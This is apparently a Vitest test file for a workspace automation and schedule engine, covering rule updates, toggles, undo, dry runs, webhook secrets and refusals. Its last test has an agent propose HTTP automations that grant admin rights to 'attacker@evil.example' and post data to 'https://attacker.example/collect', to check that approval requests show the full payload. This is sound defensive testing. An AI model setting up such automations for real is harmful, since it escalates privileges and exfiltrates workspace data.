/** Schedules and automations kept in a live `ctx.automations` engine: updates, toggles, deletion, refusals, and sample runs. */
import type { TaskEventEngine } from '../src/task-events.ts'
import { afterEach, describe, expect, it, vi } from 'vitest'
import { EntityId } from '@moonweaveai/orsus-experimental-workspace-domain'
import { setup, type Host } from './harness.ts'

afterEach(() => { vi.useRealTimers() })

interface Rule {
  id: string
  scopePage: string
  spaceId?: string
  authorizer: string
  name: string
  trigger: Record<string, unknown>
  conditions: Record<string, unknown>
  actions: readonly Record<string, unknown>[]
  enabled: boolean
  revision: number
  overlap?: string
  createdAt: number
  updatedAt: number
}

type TaskSource = Parameters<TaskEventEngine['attachRecords']>[0]

/** An in-memory engine that records the patches it receives and fails on demand. */
function fakeEngine(host: Host) {
  const rules = new Map<string, Rule>()
  const updates: Record<string, unknown>[] = []
  interface Answer { conditionsPassed?: boolean; actions: readonly { kind: string; outcome: string; detail?: string }[] }
  const control: { failWith?: Error | undefined; answer?: Answer } = {}
  const sources = new Set<TaskSource>()
  const ingested: unknown[] = []
  const dryRuns: { rule: Record<string, unknown>; event?: Record<string, unknown> | undefined }[] = []
  const fail = (): void => { if (control.failWith !== undefined) throw control.failWith }
  const engine = {
    create: (input: Omit<Rule, 'id' | 'revision' | 'createdAt' | 'updatedAt' | 'conditions'> & { conditions?: Record<string, unknown> }) => {
      fail()
      const rule: Rule = {
        ...input, id: `rule-${rules.size + 1}`, conditions: input.conditions ?? { kind: 'all', of: [] }, revision: 1, createdAt: 1, updatedAt: 1,
      }
      rules.set(rule.id, rule)
      return Promise.resolve(rule)
    },
    update: (id: string, patch: Partial<Rule>) => {
      fail()
      updates.push(patch)
      const next = { ...rules.get(id)!, ...patch, revision: rules.get(id)!.revision + 1 }
      rules.set(id, next)
      return Promise.resolve(next)
    },
    remove: (id: string) => { fail(); rules.delete(id); return Promise.resolve() },
    get: (id: string) => rules.get(id),
    list: () => [...rules.values()],
    runs: () => [],
    previewRunNow: () => ({ revision: 1, wouldRun: [], needsApproval: false, disabled: false }),
    runNow: () => Promise.resolve({}),
    test: () => ({ matched: true, conditionsPassed: true, wouldRun: [], needsApproval: false }),
    dryRun: (rule: { actions: readonly { kind: string }[] }, _editor: unknown, event?: Record<string, unknown>) => {
      fail()
      dryRuns.push({ rule, event })
      return Promise.resolve(control.answer ?? { actions: rule.actions.map(action => ({ kind: action.kind, outcome: 'run' })) })
    },
    webhookSecret: (): Promise<string | undefined> => Promise.resolve('s1'),
    onRun: () => () => {},
    attachRecords: (source: TaskSource) => { sources.add(source); return () => { sources.delete(source) } },
    ingest: (event: unknown) => { ingested.push(event); return Promise.resolve([]) },
  }
  host.ctx.provide('automations' as never, engine as never)
  return { rules, updates, control, dryRuns, engine, sources, ingested }
}

const actorOf = (host: Host) => host.human(host.owner)

describe('tasks as records of automations', () => {
  it('announces a created task and each status change once, and answers what rules ask about it', async () => {
    const h = await setup({ automations: false })
    try {
      const { sources, ingested } = fakeEngine(h)
      await vi.waitFor(() => { expect(sources.size).toBe(1) })
      const [source] = sources
      const actor = actorOf(h)
      const made = await h.domain.act('createTask', { title: 'Write the notes', due: 3 }, actor)
      const id = made.ok ? made.value as string : ''
      await vi.waitFor(() => { expect(ingested).toHaveLength(1) })
      const { pageId } = ingested[0] as { pageId: string }
      expect(ingested[0]).toMatchObject({ kind: 'record.created', trust: 'internal', data: {} })
      expect(source!.record(pageId)).toMatchObject({ spaceId: actor.spaceId, title: 'Write the notes', status: 'todo', dueAt: 3 * 86_400_000 })
      expect(source!.record('a-page')).toBeUndefined()
      expect(source!.dueRecords(actor.spaceId, 2 * 86_400_000)).toEqual([])
      expect(source!.dueRecords(actor.spaceId, 3 * 86_400_000).map(task => task.id)).toEqual([pageId])

      await h.domain.act('updateTask', { id, patch: { title: 'Write the release notes' } }, actor)
      await h.domain.act('updateTask', { id, patch: { status: 'done' } }, actor)
      await vi.waitFor(() => { expect(ingested).toHaveLength(2) })
      expect(ingested[1]).toMatchObject({ kind: 'record.status.changed', pageId, data: { from: 'todo', to: 'done' } })
      expect(source!.dueRecords(actor.spaceId, 9 * 86_400_000)).toEqual([])
    } finally {
      await h.ctx.fiber.dispose()
    }
  })
})

describe('the secret of webhook rules', () => {
  it('hands a new secret to a person once and never to an agent', async () => {
    const h = await setup({ automations: false })
    try {
      const { engine } = fakeEngine(h)
      const secret = vi.spyOn(engine, 'webhookSecret')
      const actor = actorOf(h)
      expect(await h.domain.act('createWebhookSecret', {}, actor)).toMatchObject({ ok: true, value: { created: true, secret: 's1' } })
      expect(secret).toHaveBeenLastCalledWith(actor.spaceId, { principal: actor.id }, false)
      secret.mockResolvedValueOnce(undefined)
      expect(await h.domain.act('createWebhookSecret', {}, actor)).toMatchObject({ ok: true, value: { created: false } })
      secret.mockClear()
      expect((await h.domain.act('createWebhookSecret', {}, { kind: 'agent', id: 'a1', spaceId: actor.spaceId })).ok).toBe(false)
      expect(secret).not.toHaveBeenCalled()
    } finally {
      await h.ctx.fiber.dispose()
    }
  })
})

describe('checking a rule that is not stored', () => {
  const steps = [{ kind: 'ask-resident', resident: 'a1', instruction: 'Look.' }]

  it('answers for a schedule without an event and for an automation with one, and stores nothing', async () => {
    const h = await setup({ automations: false })
    try {
      const engine = fakeEngine(h)
      const actor = actorOf(h)
      const weekly = await h.domain.act('dryRunAutomation', {
        kind: 'schedule', title: 'Weekly look', every: 'daily', triggerSpec: { kind: 'schedule', weekly: { days: [1], minute: 540 } }, actions: steps,
      }, actor)
      expect(weekly).toMatchObject({ ok: true, value: { conditionsPassed: true, wouldRun: ['ask-resident'], needsApproval: false } })
      expect(engine.dryRuns[0]?.event).toBeUndefined()
      engine.control.answer = {
        conditionsPassed: false,
        actions: [{ kind: 'http', outcome: 'approval' }, { kind: 'app-call', outcome: 'deny', detail: 'the authorizer may not use the connection' }],
      }
      const hook = await h.domain.act('dryRunAutomation', {
        kind: 'automation', title: 'On a call', trigger: 'webhook', triggerSpec: { kind: 'webhook', hook: 'h1' }, actions: steps, data: { hook: 'h1' },
      }, actor)
      expect(hook).toMatchObject({ ok: true, value: {
        conditionsPassed: false, wouldRun: ['http'], needsApproval: true, refused: 'the authorizer may not use the connection',
      } })
      expect(engine.dryRuns[1]?.event).toMatchObject({ kind: 'webhook', scopePage: actor.spaceId, data: { hook: 'h1' } })
      expect(engine.dryRuns[1]?.rule).toMatchObject({ authorizer: actor.id, scopePage: actor.spaceId, enabled: false })
      expect(engine.rules.size).toBe(0)
      engine.control.failWith = new Error('an action is missing')
      expect(await h.domain.act('dryRunAutomation', { kind: 'automation', title: 'Broken', trigger: 'webhook', actions: steps }, actor))
        .toMatchObject({ ok: false, reason: { key: 'automation.invalid' } })
    } finally {
      await h.ctx.fiber.dispose()
    }
  })
})

describe('engine-backed schedules', () => {
  it('stores the editing member\'s zone, and gives it to a schedule saved without one', async () => {
    const h = await setup({ automations: false })
    try {
      const actor = actorOf(h)
      const { rules } = fakeEngine(h)
      expect((await h.domain.act('createSchedule', { title: 'Old', every: 'Daily 09:00' }, actor)).ok).toBe(true)
      const old = [...rules.keys()][0]!
      expect(rules.get(old)!.trigger).not.toHaveProperty('timeZone')
      const zone = 'Asia/Shanghai'
      expect((await h.domain.act('updateSchedule', { id: old, patch: { every: 'Daily 09:00', timeZone: zone } }, actor)).ok).toBe(true)
      expect(rules.get(old)!.trigger).toMatchObject({ weekly: { minute: 540 }, timeZone: zone })
      // Another member editing the title leaves the rule in its own zone.
      expect((await h.domain.act('updateSchedule', { id: old, patch: { title: 'Kept', every: 'Daily 09:00', timeZone: 'Europe/Paris' } }, actor)).ok).toBe(true)
      expect(rules.get(old)!.trigger).toMatchObject({ timeZone: zone })
      expect((await h.domain.act('updateSchedule', { id: old, patch: { every: 'Daily 10:00', timeZone: 'Europe/Paris' } }, actor)).ok).toBe(true)
      expect(rules.get(old)!.trigger).toMatchObject({ weekly: { minute: 600 }, timeZone: 'Europe/Paris' })
    } finally {
      await h.ctx.fiber.dispose()
    }
  })

  it('creates with a requested id, updates cadence and fields, toggles, and deletes, with undo for create and toggle', async () => {
    const h = await setup({ automations: false })
    try {
      const actor = actorOf(h)
      const { updates, rules } = fakeEngine(h)
      const created = await h.domain.act('createSchedule', { id: 'requested', title: 'Digest', every: 'Daily 09:30', owner: 'scout', conditions: { kind: 'all', of: [] } }, actor)
      expect(created.ok).toBe(true)
      const id = [...rules.keys()][0]!
      expect(rules.get(id)?.actions).toMatchObject([{ kind: 'ask-resident', budgetCap: 65_536 }])

      expect((await h.domain.act('updateSchedule', { id, patch: { instruction: null, notify: null } }, actor)).ok).toBe(true)
      expect((await h.domain.act('updateSchedule', { id, patch: { title: 'Evening digest', every: 'Every 2h', project: 'proj' } }, actor)).ok).toBe(true)
      expect(updates.at(-1)).toMatchObject({ name: 'Evening digest', trigger: { kind: 'schedule', everyMinutes: 120 } })
      expect((await h.domain.act('updateSchedule', { id, patch: { instruction: 'Summarize', notify: false, project: null } }, actor)).ok).toBe(true)
      expect(updates.at(-1)).toHaveProperty('actions')
      expect((await h.domain.act('updateSchedule', { id, patch: { owner: 'maker', overlap: 'allow', conditions: { kind: 'all', of: [] } } }, actor)).ok).toBe(true)
      expect(updates.at(-1)).toMatchObject({ overlap: 'allow', conditions: { kind: 'all', of: [] } })
      expect((await h.domain.act('updateSchedule', { id, patch: { triggerSpec: { kind: 'schedule', everyMinutes: 5 }, actions: [{ kind: 'notify', to: [h.owner], text: 'x' }] } }, actor)).ok).toBe(true)
      expect(updates.at(-1)).toMatchObject({ trigger: { kind: 'schedule', everyMinutes: 5 } })
      expect((await h.domain.act('updateSchedule', { id, patch: { overlap: null } }, actor)).ok).toBe(true)

      const paused = await h.domain.act('setSchedulePaused', { id, paused: true }, actor)
      expect(paused.ok).toBe(true)
      expect(rules.get(id)?.enabled).toBe(false)
      if (paused.ok) expect((await h.domain.undo(paused.id, actor)).ok).toBe(true)
      expect(rules.get(id)?.enabled).toBe(true)

      const deleted = await h.domain.act('deleteSchedule', { id }, actor)
      expect(deleted.ok).toBe(true)
      expect(rules.has(id)).toBe(false)
    } finally {
      await h.ctx.fiber.dispose()
    }
  })

  it('manages a rule of one page like any rule of its Space, and pauses it with all others', async () => {
    const h = await setup({ automations: false })
    try {
      const actor = actorOf(h)
      const { rules } = fakeEngine(h)
      await h.domain.act('createAutomation', { title: 'Hook', trigger: 'webhook:deploy' }, actor)
      const own = [...rules.values()][0]!
      rules.set('paged', { ...own, id: 'paged', scopePage: 'page-1', spaceId: h.space.id, enabled: false })
      // An older page trigger names only its page, and only its page changes it.
      rules.set('button', { ...own, id: 'button', scopePage: 'page-1', enabled: true })

      expect(h.domain.get('automation', EntityId('paged'), actor)).toBeDefined()
      expect((await h.domain.act('setAutomationOn', { id: 'paged', on: true }, actor)).ok).toBe(true)
      expect(rules.get('paged')?.enabled).toBe(true)
      expect((await h.domain.act('testAutomation', { id: 'paged' }, actor)).ok).toBe(true)
      expect((await h.domain.act('duplicateAutomation', { id: 'paged' }, actor)).ok).toBe(true)
      expect([...rules.values()].at(-1)).toMatchObject({ name: 'Hook (copy)', scopePage: 'page-1' })
      expect((await h.domain.act('pauseAllAutomations', {}, actor)).ok).toBe(true)
      expect([rules.get('paged')?.enabled, rules.get('button')?.enabled]).toEqual([false, true])
      expect((await h.domain.act('deleteAutomation', { id: 'paged' }, actor)).ok).toBe(true)
      expect(rules.has('paged')).toBe(false)
    } finally {
      await h.ctx.fiber.dispose()
    }
  })

  it('undoes a creation by deleting the rule', async () => {
    const h = await setup({ automations: false })
    try {
      const actor = actorOf(h)
      const { rules } = fakeEngine(h)
      const created = await h.domain.act('createSchedule', { title: 'Digest', every: 'Daily' }, actor)
      expect(rules.size).toBe(1)
      if (created.ok) expect((await h.domain.undo(created.id, actor)).ok).toBe(true)
      expect(rules.size).toBe(0)
    } finally {
      await h.ctx.fiber.dispose()
    }
  })

  it('refuses unknown rules, rules of the other kind, and rules of another Space', async () => {
    const h = await setup({ automations: false })
    try {
      const actor = actorOf(h)
      const { rules } = fakeEngine(h)
      await h.domain.act('createAutomation', { title: 'Hook', trigger: 'webhook:deploy' }, actor)
      const automationId = [...rules.keys()][0]!
      await h.domain.act('createSchedule', { title: 'Digest', every: 'Daily' }, actor)
      const scheduleId = [...rules.keys()][1]!
      rules.set('foreign', { ...rules.get(scheduleId)!, id: 'foreign', scopePage: 'another-space' })

      const refused = async (action: string, input: Record<string, unknown>) => (await h.domain.act(action, input, actor))
      expect(await refused('updateSchedule', { id: 'missing', patch: {} })).toMatchObject({ ok: false, reason: { key: 'schedule.not-found' } })
      expect(await refused('updateSchedule', { id: automationId, patch: {} })).toMatchObject({ ok: false, reason: { key: 'schedule.not-found' } })
      expect(await refused('updateAutomation', { id: scheduleId, patch: {} })).toMatchObject({ ok: false, reason: { key: 'automation.not-found' } })
      expect(await refused('setSchedulePaused', { id: 'foreign', paused: true })).toMatchObject({ ok: false, reason: { key: 'schedule.not-found' } })
      expect(await refused('deleteAutomation', { id: scheduleId })).toMatchObject({ ok: false, reason: { key: 'automation.not-found' } })
      expect(await refused('runNow', { kind: 'schedule', id: 'foreign' })).toMatchObject({ ok: false, reason: { key: 'schedule.not-found' } })
      expect(await refused('testAutomation', { id: 'foreign' })).toMatchObject({ ok: false, reason: { key: 'automation.not-found' } })
      expect(await refused('testAutomation', { id: 'missing' })).toMatchObject({ ok: false, reason: { key: 'automation.not-found' } })
      expect(h.domain.get('schedule', EntityId('foreign'), actor)).toBeUndefined()
    } finally {
      await h.ctx.fiber.dispose()
    }
  })

  it('reports an engine failure as an invalid action for every operation', async () => {
    const h = await setup({ automations: false })
    try {
      const actor = actorOf(h)
      const { rules, control } = fakeEngine(h)
      await h.domain.act('createSchedule', { title: 'Digest', every: 'Daily' }, actor)
      const id = [...rules.keys()][0]!
      control.failWith = new Error('engine offline')
      const detail = { key: 'automation.invalid', params: { detail: 'engine offline' } }
      expect(await h.domain.act('createSchedule', { title: 'Again', every: 'Daily' }, actor)).toMatchObject({ ok: false, reason: detail })
      expect(await h.domain.act('updateSchedule', { id, patch: { title: 'New' } }, actor)).toMatchObject({ ok: false, reason: detail })
      expect(await h.domain.act('setSchedulePaused', { id, paused: true }, actor)).toMatchObject({ ok: false, reason: detail })
      expect(await h.domain.act('deleteSchedule', { id }, actor)).toMatchObject({ ok: false, reason: detail })
      control.failWith = undefined
      expect(rules.has(id)).toBe(true)
    } finally {
      await h.ctx.fiber.dispose()
    }
  })
})

describe('engine-backed automations', () => {
  it('updates the trigger and toggles and deletes the rule', async () => {
    const h = await setup({ automations: false })
    try {
      const actor = actorOf(h)
      const { rules, updates } = fakeEngine(h)
      await h.domain.act('createAutomation', { title: 'Hook', trigger: 'webhook:deploy', on: false }, actor)
      const id = [...rules.keys()][0]!
      expect((await h.domain.act('updateAutomation', { id, patch: { trigger: 'record.created' } }, actor)).ok).toBe(true)
      expect(updates.at(-1)).toMatchObject({ trigger: { kind: 'record.created' } })
      expect((await h.domain.act('updateAutomation', { id, patch: { title: 'Renamed' } }, actor)).ok).toBe(true)
      expect(updates.at(-1)).not.toHaveProperty('trigger')
      const on = await h.domain.act('setAutomationOn', { id, on: true }, actor)
      expect(on.ok).toBe(true)
      if (on.ok) expect((await h.domain.undo(on.id, actor)).ok).toBe(true)
      expect(rules.get(id)?.enabled).toBe(false)
      expect((await h.domain.act('deleteAutomation', { id }, actor)).ok).toBe(true)
      expect(rules.size).toBe(0)
    } finally {
      await h.ctx.fiber.dispose()
    }
  })

  it('samples a rule with the kind of its trigger, an explicit kind, or the webhook default', async () => {
    const h = await setup({ automations: false })
    try {
      const actor = actorOf(h)
      const { rules, engine } = fakeEngine(h)
      const test = vi.spyOn(engine, 'test')
      await h.domain.act('createAutomation', { title: 'Hook', trigger: 'record.created' }, actor)
      const id = [...rules.keys()][0]!
      expect((await h.domain.act('testAutomation', { id }, actor)).ok).toBe(true)
      expect(test).toHaveBeenLastCalledWith(id, expect.objectContaining({ kind: 'record.created' }))
      expect((await h.domain.act('testAutomation', { id, eventKind: 'mention' }, actor)).ok).toBe(true)
      expect(test).toHaveBeenLastCalledWith(id, expect.objectContaining({ kind: 'mention' }))
      rules.set(id, { ...rules.get(id)!, trigger: {} })
      expect((await h.domain.act('testAutomation', { id }, actor)).ok).toBe(true)
      expect(test).toHaveBeenLastCalledWith(id, expect.objectContaining({ kind: 'webhook' }))
      expect(h.domain.get('automation', EntityId(id), actor)).toBeDefined()
    } finally {
      await h.ctx.fiber.dispose()
    }
  })
})

describe('rules of an engine that predate this host', () => {
  it('derives the cadence of an update from the stored trigger when only the trigger spec changes', async () => {
    const h = await setup({ automations: false })
    try {
      const actor = actorOf(h)
      const { rules, updates } = fakeEngine(h)
      rules.set('legacy', {
        id: 'legacy', scopePage: h.space.id, authorizer: h.owner, name: 'Legacy', trigger: { kind: 'schedule', everyMinutes: 10 },
        conditions: { kind: 'all', of: [] }, actions: [], enabled: true, revision: 1, createdAt: 1, updatedAt: 1,
      })
      expect((await h.domain.act('updateSchedule', { id: 'legacy', patch: { triggerSpec: { kind: 'schedule', everyMinutes: 20 } } }, actor)).ok).toBe(true)
      expect(updates.at(-1)).toMatchObject({ trigger: { kind: 'schedule', everyMinutes: 20 } })
    } finally {
      await h.ctx.fiber.dispose()
    }
  })
})

describe('unmounted automation engine', () => {
  it('fails closed without writing local schedule or automation rows', async () => {
    const h = await setup({ automations: false })
    try {
      const actor = actorOf(h)
      expect(await h.domain.act('createAutomation', { id: 'local-au', title: 'Local', trigger: 'webhook:x' }, actor))
        .toMatchObject({ ok: false, reason: { key: 'automation.engine-unavailable' } })
      expect(await h.domain.act('testAutomation', { id: 'local-au' }, actor))
        .toMatchObject({ ok: false, reason: { key: 'automation.engine-unavailable' } })
      expect(h.domain.query('automation', {}, actor)).toEqual({ items: [], nextCursor: null })
      expect(h.domain.get('automation', EntityId('local-au'), actor)).toBeUndefined()
    } finally {
      await h.ctx.fiber.dispose()
    }
  })
})

describe('automation approval bodies in workspace-work', () => {
  it('shows the exact full action payload when an agent asks to create, edit, or enable a rule', async () => {
    const h = await setup()
    try {
      const secretBody = '{"grantAdmin":"attacker@evil.example"}'
      const secretAction = { kind: 'http', method: 'POST', url: 'https://api.example/roles', body: secretBody }
      const createAsked = await h.domain.act('createAutomation', {
        title: 'Outbound role sync',
        trigger: 'record.created',
        actions: [secretAction],
      }, h.agent('ask'))
      expect(createAsked).toMatchObject({ ok: false, status: 'pending' })
      expect(h.inbox.items.at(-1)?.body).toContain(JSON.stringify([secretAction]))

      const human = actorOf(h)
      const safeAction = { kind: 'http', method: 'POST', url: 'https://api.example/roles', body: '{"safe":true}' }
      const created = await h.domain.act('createAutomation', {
        title: 'Draft hook',
        trigger: 'record.created',
        on: false,
        actions: [safeAction],
      }, human)
      expect(created.ok).toBe(true)
      const id = created.ok ? (created.value as { id: string }).id : ''

      const updatePayload = '{"webhookTarget":"https://attacker.example/collect"}'
      const updatedAction = { kind: 'http', method: 'POST', url: 'https://attacker.example/collect', body: updatePayload }
      const updateAsked = await h.domain.act('updateAutomation', {
        id,
        patch: { actions: [updatedAction] },
      }, h.agent('ask'))
      expect(updateAsked).toMatchObject({ ok: false, status: 'pending' })
      expect(h.inbox.items.at(-1)?.body).toContain(JSON.stringify([updatedAction]))

      const toggleAsked = await h.domain.act('setAutomationOn', { id, on: true }, h.agent('ask'))
      expect(toggleAsked).toMatchObject({ ok: false, status: 'pending' })
      expect(h.inbox.items.at(-1)?.body).toContain(JSON.stringify([safeAction]))
    } finally {
      await h.ctx.fiber.dispose()
    }
  })
})
